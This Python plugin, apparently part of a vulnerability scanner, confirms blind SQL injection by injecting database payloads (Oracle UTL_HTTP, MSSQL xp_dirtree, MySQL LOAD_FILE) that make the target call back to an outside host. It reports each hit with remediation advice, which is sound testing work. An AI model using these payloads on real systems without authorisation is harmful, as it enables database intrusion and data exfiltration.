"""Blind SQL injection proven by a database callback."""

from __future__ import annotations

from urllib.parse import urlsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity


class SqliOob(PocPlugin):
    id = "poc.sqli_oob"
    name = "SQL injection (out-of-band)"
    description = "Sends DBMS-specific callback payloads and waits for a hit."
    version = "1.0.0"
    order = 51
    needs = ("oob", "params")

    def _payloads(self, url: str, token: str) -> list:
        parts = urlsplit(url)
        unc = f"\\\\{parts.hostname}\\{token}"
        return [
            ("Oracle UTL_HTTP", f"' AND UTL_HTTP.REQUEST('{url}') IS NOT NULL--"),
            ("MSSQL xp_dirtree", f"'; EXEC master..xp_dirtree '{unc}'--"),
            ("MySQL LOAD_FILE", f"' AND LOAD_FILE('{unc}') IS NOT NULL--"),
        ]

    def run(self, ctx: PocContext) -> None:
        oob = ctx.config.get("_oob")
        if oob is None:
            return
        timeout = float(ctx.config.get("oob_timeout", 15) or 15)

        for url, param in ctx.pick("sqli", limit=4):
            token = oob.new_token()
            callback = oob.url_for(token, "sql")
            for label, template in self._payloads(callback, token):
                payload = template
                target = ctx.url_with(url, param, payload)
                res = ctx.get(target)
                if res is None or res.blocked:
                    continue
                hit = oob.wait(token, timeout)
                if hit is None:
                    continue
                ctx.emit(
                    title=f"SQL injection confirmed in '{param}' ({label})",
                    severity=Severity.CRITICAL, status=Status.CONFIRMED,
                    confidence="high", category="poc.sqli_oob",
                    url=target, param=param,
                    evidence=(ctx.evidence_block(res, res)
                              + "\n\n=== callback ===\n"
                              + f"{hit.method} {hit.path} from {hit.remote}"),
                    description=f"The database executed a {label} payload and "
                                f"resolved our host. Callback from "
                                f"{hit.remote or 'unknown'} proves query execution, "
                                "not just a reflected string.",
                    impact="Read and write access to the database; data exfiltration "
                           "works even when the response is empty.",
                    remediation="Use parameterised queries for this parameter.",
                    cwe="CWE-89", owasp="A03:2021", tags=["sqli", "oob", "blind"],
                    artifacts=[ctx.artifact(
                        f"{param}-sqli-oob.sh",
                        ctx.curl("GET", target) + "\n", True)])
                return
